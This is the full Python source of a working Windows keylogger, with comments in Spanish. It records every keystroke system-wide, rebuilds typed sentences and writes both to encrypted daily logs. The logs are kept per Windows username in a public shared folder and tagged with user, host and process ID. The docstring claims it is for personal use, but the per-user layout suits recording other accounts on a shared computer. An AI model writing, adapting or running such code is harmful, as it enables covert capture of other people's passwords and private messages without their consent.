"""Registro local de pulsaciones de teclado (uso personal en tu propio equipo)."""

from __future__ import annotations

import os
import platform
import sys
import threading
from collections.abc import Callable
from datetime import datetime
from pathlib import Path

from pynput import keyboard

from config_clave import MASTER_PASSWORD
from crypto_log import EncryptedLogWriter, derive_key, ensure_salt

SHARED_DATA_DIR = Path(r"C:\Users\Public\RegistroTeclas")
FRASE_IDLE_SECONDS = 5.0
SENTENCE_ENDINGS = frozenset({".", "?", "!"})


def get_install_dir() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable).resolve().parent
    return Path(os.environ.get("LOCALAPPDATA", ".")) / "RegistroTeclas"


def get_windows_user() -> str:
    return os.environ.get("USERNAME") or "desconocido"


INSTALL_DIR = get_install_dir()
WINDOWS_USER = get_windows_user()
REGISTROS_DIR = SHARED_DATA_DIR / "registros" / WINDOWS_USER


def pulsaciones_file_for_date(day: datetime | None = None) -> Path:
    target = day or datetime.now()
    return REGISTROS_DIR / f"pulsaciones-{target:%Y-%m-%d}.log.enc"


def frases_file_for_date(day: datetime | None = None) -> Path:
    target = day or datetime.now()
    return REGISTROS_DIR / f"frases-{target:%Y-%m-%d}.log.enc"


SPECIAL_KEY_LABELS: dict[keyboard.Key, str] = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "[ENTER]",
    keyboard.Key.tab: "[TAB]",
    keyboard.Key.backspace: "[BACKSPACE]",
    keyboard.Key.delete: "[DELETE]",
    keyboard.Key.esc: "[ESC]",
    keyboard.Key.up: "[↑]",
    keyboard.Key.down: "[↓]",
    keyboard.Key.left: "[←]",
    keyboard.Key.right: "[→]",
    keyboard.Key.home: "[HOME]",
    keyboard.Key.end: "[END]",
    keyboard.Key.page_up: "[PAGE_UP]",
    keyboard.Key.page_down: "[PAGE_DOWN]",
    keyboard.Key.caps_lock: "[CAPS_LOCK]",
    keyboard.Key.num_lock: "[NUM_LOCK]",
    keyboard.Key.scroll_lock: "[SCROLL_LOCK]",
    keyboard.Key.print_screen: "[PRINT_SCREEN]",
    keyboard.Key.pause: "[PAUSE]",
    keyboard.Key.insert: "[INSERT]",
}

FLUSH_KEYS = frozenset(
    {
        keyboard.Key.enter,
        keyboard.Key.tab,
        keyboard.Key.esc,
    }
)


def shift_pressed(pressed: set[keyboard.Key | keyboard.KeyCode]) -> bool:
    return keyboard.Key.shift in pressed or keyboard.Key.shift_r in pressed


def vk_to_char(vk: int, shift: bool) -> str | None:
    if 96 <= vk <= 105:
        return str(vk - 96)
    if 48 <= vk <= 57:
        main_row = ")!@#$%^&*(" if shift else "0123456789"
        return main_row[vk - 48]
    if 65 <= vk <= 90:
        letter = chr(vk)
        return letter if shift else letter.lower()
    oem_map: dict[int, tuple[str, str]] = {
        186: (";", ":"),
        187: ("=", "+"),
        188: (",", "<"),
        189: ("-", "_"),
        190: (".", ">"),
        191: ("/", "?"),
        192: ("`", "~"),
        219: ("[", "{"),
        220: ("\\", "|"),
        221: ("]", "}"),
        222: ("'", '"'),
        226: ("\\", "|"),
    }
    if vk in oem_map:
        return oem_map[vk][1 if shift else 0]
    return None


def format_key(
    key: keyboard.Key | keyboard.KeyCode,
    pressed: set[keyboard.Key | keyboard.KeyCode],
) -> str | None:
    if isinstance(key, keyboard.KeyCode):
        if key.char is not None:
            return key.char
        if key.vk is not None:
            mapped = vk_to_char(key.vk, shift_pressed(pressed))
            if mapped is not None:
                return mapped
            return f"[VK_{key.vk}]"
        return None

    if key in SPECIAL_KEY_LABELS:
        return SPECIAL_KEY_LABELS[key]

    if key.name:
        return f"[{key.name.upper()}]"
    return None


def is_printable_label(label: str) -> bool:
    return len(label) == 1 and not label.startswith("[")


def stop_combo_pressed(pressed: set[keyboard.Key | keyboard.KeyCode]) -> bool:
    has_ctrl = keyboard.Key.ctrl_l in pressed or keyboard.Key.ctrl_r in pressed
    has_shift = keyboard.Key.shift in pressed or keyboard.Key.shift_r in pressed
    has_q = any(
        isinstance(item, keyboard.KeyCode) and item.char and item.char.lower() == "q"
        for item in pressed
    )
    return has_ctrl and has_shift and has_q


class FraseBuffer:
    def __init__(self, on_flush: Callable[[str], None], idle_seconds: float = FRASE_IDLE_SECONDS) -> None:
        self._chars: list[str] = []
        self._on_flush = on_flush
        self._idle_seconds = idle_seconds
        self._timer: threading.Timer | None = None
        self._lock = threading.Lock()

    def _cancel_timer(self) -> None:
        if self._timer is not None:
            self._timer.cancel()
            self._timer = None

    def _schedule_flush(self) -> None:
        self._cancel_timer()
        self._timer = threading.Timer(self._idle_seconds, self._flush_idle)
        self._timer.daemon = True
        self._timer.start()

    def _flush_idle(self) -> None:
        with self._lock:
            self._flush_locked()

    def _flush_locked(self) -> None:
        text = "".join(self._chars).strip()
        self._chars.clear()
        self._cancel_timer()
        if text:
            self._on_flush(text)

    def add_char(self, char: str) -> None:
        with self._lock:
            self._chars.append(char)
            self._schedule_flush()
            if char in SENTENCE_ENDINGS:
                self._flush_locked()

    def add_space(self) -> None:
        with self._lock:
            if not self._chars or self._chars[-1] != " ":
                self._chars.append(" ")
            self._schedule_flush()

    def backspace(self) -> None:
        with self._lock:
            if self._chars:
                self._chars.pop()
            if self._chars:
                self._schedule_flush()
            else:
                self._cancel_timer()

    def flush_now(self) -> None:
        with self._lock:
            self._flush_locked()

    def clear(self) -> None:
        with self._lock:
            self._chars.clear()
            self._cancel_timer()


class RegistroTeclas:
    def __init__(self) -> None:
        REGISTROS_DIR.mkdir(parents=True, exist_ok=True)
        ensure_salt()
        self.dek = derive_key(MASTER_PASSWORD)
        self.pressed: set[keyboard.Key | keyboard.KeyCode] = set()
        self.current_day = datetime.now().date()
        self.pulsaciones_writer = EncryptedLogWriter(pulsaciones_file_for_date(), self.dek)
        self.frases_writer = EncryptedLogWriter(frases_file_for_date(), self.dek)
        self.frase_buffer = FraseBuffer(self.log_frase)

    def _sync_day(self, now: datetime) -> None:
        if now.date() == self.current_day:
            return
        self.current_day = now.date()
        self.pulsaciones_writer = EncryptedLogWriter(pulsaciones_file_for_date(now), self.dek)
        self.frases_writer = EncryptedLogWriter(frases_file_for_date(now), self.dek)

    def modifier_active(self) -> bool:
        return (
            keyboard.Key.ctrl_l in self.pressed
            or keyboard.Key.ctrl_r in self.pressed
            or keyboard.Key.alt_l in self.pressed
            or keyboard.Key.alt_r in self.pressed
            or keyboard.Key.alt_gr in self.pressed
        )

    def write_encrypted(self, writer: EncryptedLogWriter, text: str) -> None:
        now = datetime.now()
        self._sync_day(now)
        timestamp = now.strftime("%Y-%m-%d %H:%M:%S")
        writer.write(f"[{timestamp}] {text}")

    def log_tecla(self, text: str) -> None:
        self.write_encrypted(self.pulsaciones_writer, text)

    def log_frase(self, text: str) -> None:
        self.write_encrypted(self.frases_writer, text)

    def process_for_frase(self, key: keyboard.Key | keyboard.KeyCode, label: str | None) -> None:
        if self.modifier_active():
            return

        if label is not None and is_printable_label(label):
            if label == " ":
                self.frase_buffer.add_space()
            else:
                self.frase_buffer.add_char(label)
            return

        if key == keyboard.Key.space:
            self.frase_buffer.add_space()
            return

        if key == keyboard.Key.backspace:
            self.frase_buffer.backspace()
            return

        if key in FLUSH_KEYS:
            self.frase_buffer.flush_now()
            return

        if key == keyboard.Key.delete:
            self.frase_buffer.clear()

    def on_press(self, key: keyboard.Key | keyboard.KeyCode) -> bool | None:
        self.pressed.add(key)

        if stop_combo_pressed(self.pressed):
            self.frase_buffer.flush_now()
            self.log_tecla("--- SESIÓN DETENIDA (Ctrl+Shift+Q) ---")
            return False

        label = format_key(key, self.pressed)
        if label is not None:
            self.log_tecla(label)
            self.process_for_frase(key, label)
        return None

    def on_release(self, key: keyboard.Key | keyboard.KeyCode) -> None:
        self.pressed.discard(key)

    def run(self) -> None:
        host = platform.node()
        session = (
            f"--- INICIO DE SESIÓN | usuario: {WINDOWS_USER} | equipo: {host} | pid: {os.getpid()} ---"
        )
        self.log_tecla(session)
        self.log_frase(session)
        with keyboard.Listener(on_press=self.on_press, on_release=self.on_release) as listener:
            listener.join()


def main() -> int:
    try:
        RegistroTeclas().run()
    except KeyboardInterrupt:
        return 0
    except Exception as exc:  # noqa: BLE001
        try:
            ensure_salt()
            writer = EncryptedLogWriter(pulsaciones_file_for_date(), derive_key(MASTER_PASSWORD))
            writer.write(f"ERROR: {exc}")
        except Exception:
            REGISTROS_DIR.mkdir(parents=True, exist_ok=True)
            fallback = REGISTROS_DIR / "error-inicio.log"
            fallback.write_text(f"{datetime.now():%Y-%m-%d %H:%M:%S} ERROR: {exc}\n", encoding="utf-8")
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
